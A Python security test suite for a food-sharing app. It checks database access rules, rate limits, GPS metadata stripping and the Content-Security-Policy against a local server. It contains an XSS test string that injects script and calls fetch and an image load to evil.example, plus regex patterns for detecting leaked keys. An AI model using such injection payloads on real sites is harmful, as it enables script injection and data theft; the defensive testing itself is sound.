#!/usr/bin/env python3
"""The locks: who can read or change what, straight at the server as somebody with a script would, on the REAL SQL; hidden GPS data in photos and clips; the page's Content-Security-Policy.
  SB_PORT=5760 SB_TEMPLATE=<database with plan2/sql/lock.sql> /home/claude/wk/up.sh 5760 ; flock /tmp/browser.lock python3 test/lock.py [--only=walls,limits,gps,csp,comment]      Exit code 1 when anything fails.
Everybody in here is made up. Never point it at the live server: it refuses anything but localhost."""
import base64, io, json, os, re, struct, subprocess as sp, sys, tempfile, urllib.error, urllib.request, uuid
P = int(os.environ.get('SB_PORT', 5760)); F, BASE, ROOT = f'http://localhost:{P}', f'http://localhost:{P + 1}', os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
only = next((a.split('=')[1].split(',') for a in sys.argv if a.startswith('--only=')), None); fails, n = [], [0]
def step(ok, m):
    n[0] += 1
    if not ok: fails.append(m); print('  FAIL', m)
def http(m, path, body=None, who=None, head=None, again=False): # -> (status, text). who = a user id: the test server signs it, so also somebody whose account is gone but whose phone still has the key
    h = {'content-type': 'application/json', 'apikey': 'x', 'x-forwarded-for': '9.9.9.9', **(head or {})}
    if who: h['authorization'] = 'Bearer x.' + base64.urlsafe_b64encode(json.dumps({'sub': who, 'role': 'authenticated', 'exp': 4e9}).encode()).decode().rstrip('=') + '.x'
    try: r = urllib.request.urlopen(urllib.request.Request(F + path, None if body is None else json.dumps(body).encode(), h, method=m)); return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        t = e.read().decode()
        if re.search('ECONNRESET|socket hang up', t) and not again: return http(m, path, body, who, head, True) # PostgREST drops a connection now and then: such a call has tested nothing
        return e.code, t
def serve(d, port): # the built app as GitHub Pages gives it out: files as they are, any other address = the first page. (Not `vite preview`: it refuses to run beside the one of up.sh.)
    import functools, http.server, threading
    class H(http.server.SimpleHTTPRequestHandler):
        def log_message(self, *a): pass
        def send_head(self):
            if not os.path.exists(self.translate_path(self.path)): self.path = '/index.html'
            return super().send_head()
    w = http.server.ThreadingHTTPServer(('127.0.0.1', port), functools.partial(H, directory=d)); threading.Thread(target=w.serve_forever, daemon=True).start(); return w
def free(): # a port nobody has
    import socket; k = socket.socket(); k.bind(('127.0.0.1', 0)); v = k.getsockname()[1]; k.close(); return v
sql = lambda q: json.loads(http('POST', '/__sql', {'q': q})[1])
def run(q):
    s, t = http('POST', '/__run', {'q': q}); assert s == 200, t[:400]
PART = {}
def part(f): PART[f.__name__] = f; return f

@part
def walls(_):
    """Five attackers, every function and table, every id of three people. Secrets carry a mark: it may not come back to somebody it is not for, and no row of the three may change."""
    http('POST', '/__reset', {'scene': 'full', 'kid': True, 'flags': {'chat': True, 'ask': True, 'push': True}}); I = {r['username'][5:]: r['id'] for r in sql("select id,username::text from public.profiles where username like 'test.%'")}
    A, B_, K = I['ana'], I['bo'], I['kid']; ids = {k: str(uuid.uuid4()) for k in ('chat', 'msg', 'plan', 'ask', 'askchat', 'trip', 'kclip', 'krev', 'kcom', 'send', 'dish')}; pl, shop = [r['id'] for r in sql('select id from public.places order by osm_id limit 2')]
    T = {k: str(uuid.uuid4()) for k in ('alone', 'pair', 'friend', 'gone')}; q = lambda s: "'" + str(s) + "'"
    run(f"""set session_replication_role=replica;
      update public.profiles set name='MARKkidname',photo_path='{K}/MARKkidphoto.jpg' where id='{K}'; update private.accounts set born='2011-03-01' where user_id='{K}'; update private.accounts set born='1986-01-01' where user_id in ('{A}','{B_}');
      delete from public.follows where '{K}' in (follower,followee); delete from public.clips where user_id='{K}'; delete from public.checkins where user_id in ('{K}','{A}','{B_}'); delete from public.reviews where user_id='{K}'; delete from public.comments where user_id='{K}';
      insert into public.follows(follower,followee) values('{A}','{B_}'),('{B_}','{A}') on conflict do nothing;
      insert into public.clips(id,user_id,place_id,kind,media_path,dish) values('{ids['kclip']}','{K}','{pl}','image','{K}/a.jpg','Taco'); insert into public.reviews(id,user_id,place_id,stars,body) values('{ids['krev']}','{K}','{pl}',4,'good'); insert into public.comments(id,user_id,clip_id,body) values('{ids['kcom']}','{K}','{ids['kclip']}','mine');
      insert into public.checkins(user_id,place_id,shared,paid,created_at,day) values('{K}','{pl}',false,3,now()-interval '9 hours',current_date-1),('{A}','{pl}',true,2,now()-interval '30 minutes',current_date),('{A}','{shop}',false,2,now()-interval '3 days',current_date-3);
      insert into public.chats(id,kind,pair) values('{ids['chat']}','friend',least({q(A)},{q(B_)})||':'||greatest({q(A)},{q(B_)})); insert into public.chat_people(chat_id,user_id) values('{ids['chat']}','{A}'),('{ids['chat']}','{B_}'); insert into public.messages(id,chat_id,from_id,kind,body) values('{ids['msg']}','{ids['chat']}','{A}','text','MARKchat');
      insert into private.plans(id,token,host,eat_at,closes_at) values('{ids['plan']}','MARKplantokenMARKplantoken','{A}',now()+interval '3 hours',now()+interval '2 hours'); insert into private.plan_options(plan_id,place_id,pos,meters) values('{ids['plan']}','{pl}',1,100);
      insert into public.trips(id,user_id,place_id,mode) values('{ids['trip']}','{A}','{pl}','walk'); insert into public.sends(id,from_id,to_id,place_id,note) values('{ids['send']}','{A}','{B_}','{pl}','MARKnote'); insert into public.feedback(user_id,body) values('{A}','MARKfeedback'); insert into private.errors(user_id,place,message) values('{A}','x','MARKerror'); insert into private.removals(kind,contact,said_true,who) values('me','MARKcontact',true,'x');
      insert into public.place_team(place_id,user_id,role) values('{shop}','{B_}','owner'); insert into public.shop_pages(place_id,live,ask_on) values('{shop}',true,true) on conflict(place_id) do update set live=true; insert into private.shop_drafts(place_id,data) values('{shop}','{{"line":"MARKdraft"}}'); insert into private.push_subs(user_id,endpoint,p256dh,auth) values('{A}','https://fcm.googleapis.com/MARKpush',repeat('A',87),repeat('A',22)); insert into public.dishes(id,place_id,name) values('{ids['dish']}','{shop}','Pie');
      insert into public.chats(id,kind,place_id) values('{ids['askchat']}','ask','{shop}'); insert into public.asks(id,chat_id,user_id,place_id,kind,table_name,ends_at) values('{ids['ask']}','{ids['askchat']}','{A}','{shop}','table','MARKtable',now()+interval '1 hour'); insert into public.blocks(blocker,blocked) values('{K}','{B_}');
      insert into auth.users(id,email) select x::uuid,'t'||o||'@try.scrollbite.invalid' from unnest(array[{','.join(map(q, T.values()))}]) with ordinality z(x,o); insert into public.profiles(id,username,name) select x::uuid,'taco.100'||o,'Taco '||chr(64+o::int) from unnest(array[{','.join(map(q, T.values()))}]) with ordinality z(x,o); insert into private.accounts(user_id,how,tester) select x::uuid,'invite',true from unnest(array[{','.join(map(q, T.values()))}]) x;
      insert into public.follows(follower,followee) values('{T['alone']}','{T['pair']}'),('{T['pair']}','{T['alone']}'),('{T['friend']}','{A}'),('{A}','{T['friend']}');
      set session_replication_role=origin; delete from auth.users where id='{T['gone']}'""") # gone: ended the test, the phone still has the key for up to an hour
    TB = [r['t'] for r in sql("select c.conrelid::regclass::text t from pg_constraint c where c.contype='f' and c.confrelid='public.profiles'::regclass group by 1 order by 1")]; cols = {t: [r['a'] for r in sql(f"select distinct a.attname a from pg_constraint c join pg_attribute a on a.attrelid=c.conrelid and a.attnum=c.conkey[1] where c.contype='f' and c.confrelid='public.profiles'::regclass and c.conrelid='{t}'::regclass")] for t in TB}
    three = f"('{A}','{B_}','{K}')"; noisy = "-array['like_count','comment_count','at','sent_at','tested_at']"
    state = lambda: {r['t']: r['h'] for r in sql(' union all '.join([f"select '{t}' t,(select md5(coalesce(string_agg((to_jsonb(x){noisy})::text,'|' order by to_jsonb(x)::text),'')) from {t} x where {' or '.join(f'{c} in {three}' for c in cols[t])}) h" for t in TB if t not in ('follows', 'reports', 'blocks', 'chat_people')] + [f"select 'profiles' t,(select md5(string_agg((to_jsonb(x))::text,'|' order by id)) from public.profiles x where id in {three}) h", f"select 'shop' t,(select md5(string_agg(to_jsonb(x)::text,'|')) from public.shop_pages x) h", "select 'places' t,(select md5(string_agg(to_jsonb(x)::text,'|' order by id)) from public.places x) h"]))}
    fns = sql("select p.proname f,p.proargnames[1:p.pronargs] a,(select array_agg(format_type(t,null)) from unnest(p.proargtypes) t) t,has_function_privilege('anon',p.oid,'execute') anon from pg_proc p where p.pronamespace='public'::regnamespace and (has_function_privilege('anon',p.oid,'execute') or has_function_privilege('authenticated',p.oid,'execute')) order by 1"); step(len(fns) > 100, f'{len(fns)} functions a phone may call')
    WORD = {'p_do': ['hide', 'ban'], 'p_kind': ['person', 'clip', 'table'], 'p_role': ['owner'], 'p_what': ['shut', 'on', 'remove'], 'p_how': ['early'], 'p_answer': ['vote'], 'p_token': ['MARKguess'], 'p_username': ['test.kid'], 'p_key': ['chat'], 'p_state': ['paid'], 'p_endpoint': ['https://fcm.googleapis.com/MARKpush']}
    pool = [A, K, ids['chat'], ids['msg'], ids['plan'], ids['ask'], ids['askchat'], ids['trip'], ids['kclip'], ids['krev'], ids['send'], ids['dish'], shop, pl]
    def args(f, i, w):
        o = {}
        for a, t in zip(f['a'] or [], f['t'] or []):
            v = i if t == 'uuid' else [i] if t == 'uuid[]' else ['taco'] if t == 'text[]' else WORD.get(a, ['hello'])[w % len(WORD.get(a, ['x']))] if t == 'text' else (40.0362 if 'lat' in a else -75.0465 if 'lng' in a else 5) if t == 'double precision' else 1 if t in ('integer', 'bigint') else True if t == 'boolean' else [1] if t == 'integer[]' else '2026-12-23T20:00:00Z' if 'timestamp' in t else '2026-12-01' if t == 'date' else {} if t == 'jsonb' else None
            if a == 'p_place' and t == 'uuid' and i not in (shop, pl) and (f['t'] or []).count('uuid') > 1: v = shop
            if a == 'p_endpoint' and f['f'] == 'push_add': v = 'https://fcm.googleapis.com/other'
            o[a] = v
        return o
    # what each may see: a friend's own words and name are for the friend; the name of somebody under 18 is for nobody here
    OKAY = {('friend', 'my_chats')}; calls = 0; was = state(); who = {'guest': None, **{k: v for k, v in T.items()}}; back = []
    SKIP = {'log_error', 'count_it', 'ask_removal', 'set_birthday', 'guest_go'}
    for name, me in who.items():
        for f in fns:
            if f['f'] in SKIP or (name == 'guest' and not f['anon']): continue
            uu = any('uuid' in t for t in f['t'] or [])
            for i in (pool if uu else pool[:1]):
                for w in range(2 if any(a in WORD for a in f['a'] or []) else 1):
                    s, t = http('POST', '/rest/v1/rpc/' + f['f'], args(f, i, w), me, {'x-forwarded-for': f'9.9.{calls // 250}.{calls % 250}'}); calls += 1
                    if s >= 500: back.append(f"{name} {f['f']} {s} {t[:80]}")
                    for m in set(re.findall('MARK[a-z]+', t)) - ({'MARKguess'}): step((name, f['f']) in OKAY, f"{name} read {m} through {f['f']}")
                    if name == 'guest' and A in re.sub(r'"(media|poster)_path":"[^"]*"', '', t): step(False, f"guest got a member's id through {f['f']}")
            now = state(); diff = [k for k in now if now[k] != was[k]]; step(not diff, f"{name} changed {diff} through {f['f']}"); was = now
    print(f'  {calls} calls, {len(fns)} functions, 5 people. Answers over 499: {sorted(set(back)) or "none"}')
    tables = [r['t'] for r in sql("select tablename t from pg_tables where schemaname='public' union select viewname from pg_views where schemaname='public'")]; w = 0
    for name, me in who.items():
        for t in tables:
            s, x = http('GET', f'/rest/v1/{t}?select=*&limit=500', None, me); marks = set(re.findall('MARK[a-z]+', x)); w += 1; step(not marks, f'{name} read {marks} from {t}')
            c = sql(f"select a.attname a from pg_attribute a where attrelid='public.{t}'::regclass and attnum>0 and not attisdropped")
            for a in [z['a'] for z in c]: # column by column: what select=* refuses as a whole may still be open one by one
                s, x = http('GET', f'/rest/v1/{t}?select={a}&limit=500', None, me); w += 1; marks = set(re.findall('MARK[a-z]+', x)); step(not marks, f'{name} read {marks} from {t}.{a}')
            key = next((z['a'] for z in c if z['a'] in ('user_id', 'from_id', 'follower', 'blocker', 'by_id', 'host')), 'id')
            for m in ('PATCH', 'DELETE'):
                for a in (key, 'id'):
                    if any(z['a'] == a for z in c):
                        for vv in (A, K, ids['kclip'], ids['msg'], ids['send'], ids['krev'], ids['kcom'], shop):
                            for b in ([None] if m == 'DELETE' else [{z: 'x'} for z in ('name', 'body', 'caption', 'answer', 'line') if any(y['a'] == z for y in c)] + [{'hidden': True}]): http(m, f'/rest/v1/{t}?{a}=eq.{vv}', b, me); w += 1
            http('POST', f'/rest/v1/{t}', {key: A, 'clip_id': ids['kclip'], 'place_id': pl, 'body': 'x', 'kind': 'image', 'media_path': f'{A}/x.jpg', 'stars': 1, 'name': 'x', 'to_id': B_, 'followee': K, 'blocked': K} if t != 'comments' else {'user_id': A, 'clip_id': ids['kclip'], 'body': 'x'}, me); w += 1
        now = state(); diff = [k for k in now if now[k] != was[k]]; step(not diff, f'{name} changed {diff} by writing to tables'); was = now
    print(f'  {w} table reads and writes')
    step(len(sql(f"select 1 from public.follows where (follower='{A}' and followee='{B_}') or (follower='{B_}' and followee='{A}')")) == 2, 'nobody undid a friendship of others'); step(len(sql(f"select 1 from public.chat_people where chat_id='{ids['chat']}' and left_at is null")) == 2 and not sql(f"select 1 from public.chat_people where chat_id='{ids['chat']}' and user_id not in ('{A}','{B_}')"), 'the chat of two friends is still theirs alone'); step(sql(f"select count(*)::int n from public.blocks where blocker in {three}")[0]['n'] == 1, 'nor a block')
    # a tester may write under nobody's clip who is under 18, and post nowhere they have not been
    s, x = http('POST', '/rest/v1/comments', {'user_id': T['alone'], 'clip_id': ids['kclip'], 'body': 'hi'}, T['alone']); step(s in (401, 403), f'a tester writes under a minor\'s clip: {s}'); s, x = http('POST', '/rest/v1/clips', {'user_id': T['alone'], 'place_id': pl, 'kind': 'image', 'media_path': f"{T['alone']}/a.jpg"}, T['alone']); step(s in (401, 403), f'posts without having been there: {s}')
    s, x = http('POST', '/rest/v1/rpc/friend_visits', {}, T['friend']); v = json.loads(x); step(all(set(z) == {'user_id', 'place_id', 'day'} for z in v) and not any(z['place_id'] == pl for z in v), f'a tester who is a friend sees days, nothing of the last 3 hours, nothing private: {v}')
    s, x = http('GET', '/rest/v1/profiles?select=*', None, T['gone']); s2, y = http('GET', '/rest/v1/profiles?select=id,name', None, T['gone']); step(y in ('[]', ''), f'after the test is ended the old key opens nothing: {y[:80]}')
    s, x = http('GET', '/rest/v1/feed?select=user_id,name,place_id,created_at&user_id=eq.' + K, None, T['alone']); print('  known and left: a member sees of a minor\'s clip', {k: ('id' if 'id' in k else v) for k, v in (json.loads(x) or [{}])[0].items()})

@part
def limits(_): # joining over HTTP the way the phone does, and what a guest can fill
    http('POST', '/__reset', {'scene': 'full'}); uses = lambda: sql("select uses from private.invites where code='TEST-CODE'")[0]['uses']; u0 = uses()
    def join(i, mail='@try.scrollbite.invalid'): return json.loads(http('POST', '/functions/v1/account', {'action': 'join', 'code': 'TEST-CODE', 'email': f'l{i}{mail}', 'password': 'password1', 'username': f'lock.{i}', 'name': 'Lo', 'age13': True})[1])
    r = [join(i) for i in range(10)]; step(all(x['ok'] for x in r) and uses() == u0, f'ten friends on one Wi-Fi are all in, no place of the invite used: {[x for x in r if not x["ok"]]}, {uses()}'); r = [join(i) for i in range(10, 50)]; step(sum(x['ok'] for x in r) == 30 and r[-1] == {'ok': False, 'reason': 'slow'}, f"a script stops at 40 an hour: {sum(x['ok'] for x in r) + 10}, {r[-1]}")
    r = join(99, '@example.com'); step(r['ok'] and uses() == u0 + 1, f'somebody real still joins: {r}')
    for i in range(80): http('POST', '/rest/v1/rpc/log_error', {'p_where': 'x', 'p_message': 'y'})
    step(sql('select count(*)::int n from private.errors')[0]['n'] == 60, 'one guest address: 60 errors an hour'); 
    for i in range(30): http('POST', '/rest/v1/rpc/count_it', {'p_what': f'x{i}'}); http('POST', '/rest/v1/rpc/count_it', {'p_what': 'open'})
    step(sql('select count(*)::int n from private.day_counts')[0]['n'] == 1, 'counting makes one row a day, made-up words none')

# ---- hidden data in photos and clips. Both engines; the mark is the place itself, in every form a phone writes it.
SPOT = [b'40.0362', b'075.0465', b'+40.0362-075.0465/', b'com.apple.quicktime.location', b'ISO6709', b'\xa9xyz', b'loci', b'Exif\0\0', b'http://ns.adobe.com/xap', b'GPSLatitude', b'MARKPHONE']
def photo(kind): # a real JPEG, PNG or WebP with GPS in EXIF and XMP, as a phone writes it
    from PIL import Image, PngImagePlugin
    im = Image.effect_noise((1200, 1600), 60).convert('RGB'); ex = Image.Exif(); ex[0x010F] = 'MARKPHONE'; ex[0x0110] = 'MARKPHONE 17'; ex[0x0112] = 1; ex.get_ifd(0x8825).update({1: 'N', 2: (40.0, 2.0, 10.32), 3: 'W', 4: (75.0, 2.0, 47.4), 29: '2026:12:22'})
    xmp = b'<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"><rdf:Description xmlns:exif="http://ns.adobe.com/exif/1.0/" exif:GPSLatitude="40.0362" exif:GPSLongitude="-75.0465"/></rdf:RDF></x:xmpmeta>'; o = io.BytesIO()
    if kind == 'png': i = PngImagePlugin.PngInfo(); i.add_itxt('XML:com.adobe.xmp', xmp.decode()); i.add_text('Comment', 'GPSLatitude 40.0362'); im.resize((600, 800)).save(o, 'PNG', exif=ex, pnginfo=i)
    else: im.save(o, kind.upper(), quality=88, exif=ex, xmp=xmp)
    return o.getvalue()
def clip_file(d, ext, mbit='1500k'): # H.264 with the place in the header (as iPhone and Android write it), a text track with the place for every second (as drones do), and a loose private box
    f, t = f'{d}/c.{ext}', f'{d}/s.srt'; open(t, 'w').write('\n'.join(f'{i + 1}\n00:00:0{i},000 --> 00:00:0{i},900\nGPS 40.0362 -75.0465 MARKPHONE\n' for i in range(3)))
    sp.run(['ffmpeg', '-v', 'error', '-y', '-f', 'lavfi', '-i', 'testsrc2=size=720x1280:rate=30:duration=3', '-f', 'lavfi', '-i', 'sine=frequency=440:duration=3', '-i', t, '-map', '0', '-map', '1', '-map', '2', '-c:v', 'libx264', '-preset', 'ultrafast', '-b:v', mbit, '-pix_fmt', 'yuv420p', '-c:a', 'aac', '-c:s', 'mov_text', '-metadata', 'location=+40.0362-075.0465/', '-metadata', 'com.apple.quicktime.location.ISO6709=+40.0362-075.0465/', '-metadata', 'make=MARKPHONE', '-movflags', '+use_metadata_tags' if ext == 'mov' else '+faststart', f], check=True)
    b = open(f, 'rb').read(); x = b'MARKPHONE 40.0362'; return b + struct.pack('>I', 8 + len(x)) + b'uuid' + x
def dirty(b): return [m.decode('latin1').strip('\0') for m in SPOT if m in b]
def looks(b, kind): # it still plays, still shows
    with tempfile.NamedTemporaryFile(suffix='.' + kind) as f:
        f.write(b); f.flush(); q = json.loads(sp.run(['ffprobe', '-v', 'error', '-show_streams', '-count_frames', '-of', 'json', f.name], capture_output=True, text=True).stdout or '{}'); return sorted((s['codec_type'], int(s.get('nb_read_frames', 0)) > 0) for s in q.get('streams', []))
PREP = """const [b64, name, type, done] = arguments; const raw = Uint8Array.from(atob(b64), c => c.charCodeAt(0)); window.__out = null; if (window.__plain) delete window.VideoEncoder;
 lib.media.prepare(new File([raw], name, { type })).then(async r => { const s = async b => { const u = new Uint8Array(await b.arrayBuffer()); let x = ''; for (let i = 0; i < u.length; i += 32768) x += String.fromCharCode(...u.subarray(i, i + 32768)); return btoa(x) }; const plays = r.kind !== 'video' || await new Promise(ok => { const v = document.createElement('video'); v.muted = true; v.onloadeddata = () => ok(v.videoWidth); v.onerror = () => ok(0); setTimeout(() => ok(0), 8000); v.src = r.url; v.load() }); window.__out = { plays, type: r.type, note: r.note, data: await s(r.blob), cover: r.poster && await s(r.poster) } }).catch(e => { window.__out = { error: e.message } }); return 1"""
@part
def gps(_):
    import time; sys.path.insert(0, '/home/claude/wk'); d = tempfile.mkdtemp(prefix='sb-gps-'); q = free(); env = {**os.environ, 'VITE_SB_URL': F, 'VITE_TILES': F + '/x', 'VITE_OVERPASS': F + '/x'}
    files = {k: (photo(k), f'IMG_1.{k}', f'image/{k}') for k in ('jpeg', 'png', 'webp')}; files['mov'] = (clip_file(d, 'mov'), 'IMG_2.mov', 'video/quicktime'); files['mp4'] = (clip_file(d, 'mp4'), 'VID_2.mp4', 'video/mp4'); files['big mp4'] = (clip_file(d, 'mp4', '14M'), 'VID_3.mp4', 'video/mp4')
    for k, (b, *_x) in files.items(): step(len(dirty(b)) >= 2, f'{k}: the test file itself has the place in it: {dirty(b)}')
    sp.run(['npx', 'vite', 'build', '-c', 'test/data.page/vite.config.js', '--outDir', f'{d}/app', '--logLevel', 'error'], check=True, env=env, cwd=ROOT); srv = serve(f'{d}/app', q)
    def judge(tag, name, r):
        if not r or r.get('error'): step(False, f'{tag} {name}: {r}'); return
        b = base64.b64decode(r['data']); step(r['plays'], f'{tag} {name}: does not play in this browser'); step(not dirty(b), f'{tag} {name}: what leaves the phone still says {dirty(b)}'); step(not r['cover'] or not dirty(base64.b64decode(r['cover'])), f'{tag} {name}: the cover')
        if r['type'].startswith('video'): l = looks(b, 'mp4'); step([x for x in l if x[0] in ('audio', 'video')] == [('audio', True), ('video', True)], f'{tag} {name}: picture and sound still play: {l}')
        else:
            from PIL import Image; im = Image.open(io.BytesIO(b)); im.load(); step(im.format == 'JPEG' and not dict(im.getexif()) and 'exif' not in im.info and 'xmp' not in im.info, f'{tag} {name}: {im.format} {list(im.info)}')
        print(f"  {tag:9} {name:8} {len(files[name][0]) // 1024:5} KB -> {len(b) // 1024:5} KB {r['type']:15} place in it: {dirty(files[name][0])[:3]} -> {dirty(b) or 'nothing'}")
    def drive(tag, js):
        for name, (b, fn, ty) in files.items():
            js(PREP, base64.b64encode(b).decode(), fn, ty); t = time.time()
            while time.time() - t < 60 and js('return !window.__out'): time.sleep(.2)
            judge(tag, name, js('return window.__out'))
    from playwright.sync_api import sync_playwright
    with sync_playwright() as p:
        b = p.chromium.launch(); fn = lambda pg: lambda code, *a: pg.evaluate('([c, a]) => new Function(c).apply(null, a)', [code, list(a)])
        for tag in ('chromium', 'no shrink'): # the second = a phone that cannot make clips small: the file as it was filmed goes up, with the place blanked
            pg = b.new_page(); pg.goto(f'http://localhost:{q}/'); pg.wait_for_function('window.lib'); pg.evaluate(f"window.__plain = {json.dumps(tag != 'chromium')}"); drive(tag, fn(pg)); pg.close()
        b.close()
    from wk import WK
    w = WK(390, 844); w.go(f'http://localhost:{q}/', 3); print('  webkit has VideoEncoder:', w.js("return typeof VideoEncoder")); drive('webkit', w.js); w.quit(); srv.shutdown()

# ---- the policy: nothing of the app may bump into it, and what it is for must be stopped. Both engines, a real build.
ROUTES = ['/', '/discover', '/map', '/pick', '/friends', '/you', '/saved', '/checkin', '/place/node-101', '/go/node-101', '/create/node-101', '/try', '/shop/practice', '/shop/practice/menu', '/shop/practice/month', '/chat/practice', '/join', '/signin', '/privacy', '/terms', '/about', '/settings', '/owner', '/nowhere', '/t/#0123456789abcdefghijklmn', '/run#AAAAAAAAAAAAAAAAAAAAAAAA']
FACTS = set(re.findall(r'https?://([a-z0-9.-]+)', open(os.path.join(ROOT, 'src/facts/mayfair.js')).read().lower())) # links to the shops' own pages, never asked for by the app
LINKS_ONLY = FACTS | {'aomediacodec.github.io', 'www.webmproject.org', 'maps.apple.com', 'www.google.com', 'waze.com', 'www.instagram.com', 'www.openstreetmap.org', 'stopncii.org', 'takeitdown.ncmec.org', 'www.w3.org', 'scrollbite.app', 'rafael14741.github.io'}
@part
def csp(_):
    import functools, glob, http.server, threading, time; sys.path.insert(0, '/home/claude/wk'); d = tempfile.mkdtemp(prefix='sb-csp-'); q, q2 = free(), free()
    env = {**os.environ, 'SB_CSP': '1', 'VITE_SB_URL': F, 'VITE_OVERPASS': f'{F}/overpass-down,{F}/overpass', 'VITE_TILES': F + '/tiles-down', 'VITE_MAP_STYLE': F + '/style', 'VITE_ROUTER': F}
    sp.run(['npx', 'vite', 'build', '--mode', 'pages', '--outDir', f'{d}/pages', '--emptyOutDir', '--logLevel', 'error'], check=True, cwd=ROOT); rule = lambda f: re.search(r'Content-Security-Policy" content="([^"]+)"', open(f).read())
    for f in ('index.html', 't/index.html'):
        r = rule(f'{d}/pages/{f}'); step(r and "'unsafe-inline'" not in r[1].split('style-src')[0] and 'localhost' not in r[1], f'{f}: a policy without open doors for scripts'); h = open(f'{d}/pages/{f}').read(); step(r and h.index('Content-Security-Policy') < h.index('<script'), f'{f}: it stands before the first script')
    talk = rule(f'{d}/pages/index.html')[1]; hosts = {m for f in glob.glob(f'{d}/pages/assets/*.js') for m in re.findall(r'https://([a-z0-9-]+(?:\.[a-z0-9-]+)+)', open(f).read())}; lib = {x for x in hosts if re.search(r'maplibre|mapbox|github\.com|react\.dev|mozilla|supabase\.com|mediabunny|iana|webkit|chromium|crbug|w3c|whatwg|example', x)}
    step(not (miss := {x for x in hosts - LINKS_ONLY - lib if x not in talk}), f'hosts in the built app that the policy does not know: {miss}'); print('  hosts allowed:', sorted(x for x in hosts if x in talk))
    from PIL import Image # secrets in what is shipped: kind and file, never the value
    for f in glob.glob(f'{d}/pages/**/*', recursive=True):
        if re.search(r'\.(js|html|css|webmanifest)$', f) and (k := [n for n, r in {'jwt': r'eyJ[\w-]{15,}\.eyJ[\w-]{15,}', 'secret key': r'sb_secret_|service_role["\']?\s*[:=]\s*["\'][\w.-]{20}|sk-(ant-)?[\w-]{24}|-----BEGIN [A-Z ]*PRIVATE', 'invite': r'\b(BITE|OWNER)-[A-Z0-9]{6,}'}.items() if re.search(r, open(f).read())]): step(False, f'{os.path.basename(f)}: {k}')
    sp.run(['npx', 'vite', 'build', '--mode', 'fake', '--outDir', f'{d}/app', '--emptyOutDir', '--logLevel', 'error'], check=True, env=env, cwd=ROOT)
    ear = "<script>document.addEventListener('securitypolicyviolation',function(e){var k='sb-csp-seen',l=JSON.parse(sessionStorage.getItem(k)||'[]');l.push(e.effectiveDirective+' '+(e.blockedURI||'').slice(0,80)+' at '+location.pathname);sessionStorage.setItem(k,JSON.stringify(l))})</script>" # stands before the policy, so the policy does not count it
    for f in ('index.html', 't/index.html'): x = f'{d}/app/{f}'; h = open(x).read(); step(h.count('<meta http-equiv="Content-Security-Policy"') == 1, f'{f}: one policy'); open(x, 'w').write(h.replace('<meta http-equiv="Content-Security-Policy"', ear + '<meta http-equiv="Content-Security-Policy"', 1))
    srv = serve(f'{d}/app', q); U = f'http://localhost:{q}'
    open(f'{d}/frame.html', 'w').write(f'<!doctype html><iframe src="{U}/" width=390 height=700></iframe>'); H = type('H', (http.server.SimpleHTTPRequestHandler,), {'log_message': lambda *a: None}); web = http.server.ThreadingHTTPServer(('127.0.0.1', q2), functools.partial(H, directory=d)); threading.Thread(target=web.serve_forever, daemon=True).start()
    http_ = globals()['http']; http_('POST', '/__reset', {'scene': 'full', 'demo': True, 'kid': True, 'flags': {'chat': True}}); http_('POST', '/__owner', {})
    ATTACK = "window.__ran=0;const a=document.createElement('div');a.innerHTML='<img src=x onerror=\"window.__ran=1\">';document.body.append(a);const s=document.createElement('script');s.textContent='window.__ran=2';document.head.append(s);fetch('https://evil.example/?x=1').catch(()=>{});const i=new Image();i.src='https://evil.example/y.png';setTimeout(()=>{try{(0,eval)('window.__ran=3')}catch(e){}},0);return 1"
    seen = lambda js: js("return JSON.parse(sessionStorage.getItem('sb-csp-seen')||'[]')"); mov = clip_file(d, 'mov', '9M')
    def judge(tag, js, done): l = seen(js); step(not l, f'{tag}: {len(l)} violations: {sorted(set(l))[:6]}'); js(ATTACK); time.sleep(.8); a = seen(js); step(js('return window.__ran') == 0, f"{tag}: code got in and ran ({js('return window.__ran')})"); step(all(any(k in x for x in a) for k in ('script-src', 'connect-src https://evil', 'img-src https://evil')), f'{tag}: the attack is stopped: {a}'); print(f'  {tag}: {done} pages, {len(l)} violations; the attack: {len(a) - len(l)} stopped, none ran')
    from playwright.sync_api import sync_playwright
    with sync_playwright() as p:
        b = p.chromium.launch(args=['--use-fake-device-for-media-stream', '--use-fake-ui-for-media-stream']); c = b.new_context(viewport={'width': 390, 'height': 844}, has_touch=True, is_mobile=True, geolocation={'latitude': 40.0362, 'longitude': -75.0465, 'accuracy': 15}, permissions=['geolocation', 'camera', 'microphone']); g = c.new_page(); g.set_default_timeout(9000); js = lambda code, *a: g.evaluate('([c, a]) => new Function(c).apply(null, a)', [code, list(a)]); bad = []; g.on('console', lambda m: 'Content Security Policy' in m.text and 'evil' not in m.text and bad.append(m.text[:160]))
        for r in ROUTES[:12]: g.goto(U + r); g.wait_for_timeout(1100)
        g.goto(U + '/signin'); g.get_by_label('Email').fill('testme@example.com'); g.get_by_label('Password').fill('password1'); g.get_by_role('button', name='Sign in', exact=True).click(); g.wait_for_url(lambda u: '/signin' not in u)
        for r in ROUTES: g.goto('about:blank'); g.goto(U + r); g.wait_for_timeout(1300)
        g.goto(U + '/map'); g.locator('canvas').first.wait_for(); step(js("return [...document.querySelectorAll('canvas')].some(c=>c.width>100)"), 'the map draws')
        g.goto(U + '/checkin'); g.get_by_role('button', name=re.compile('^Check in at Test Taqueria')).first.click(); g.get_by_test_id('checked-in').wait_for(); g.goto(U + '/create/node-101'); g.locator('input[type=file]').first.set_input_files({'name': 'IMG_2.mov', 'mimeType': 'video/quicktime', 'buffer': mov}); g.get_by_test_id('preview').wait_for(timeout=30000); g.wait_for_timeout(1500); step(js("return [...document.querySelectorAll('video')].some(v=>v.src.startsWith('blob:')&&v.videoWidth>0)"), 'the clip somebody just filmed plays'); g.get_by_role('button', name='Post', exact=True).click(); t = time.time()
        while time.time() - t < 20 and not sql("select 1 from public.clips where media_path like '%.mp4' and created_at>now()-interval '1 minute' and user_id=(select id from public.profiles where username='test.me')"): time.sleep(.3)
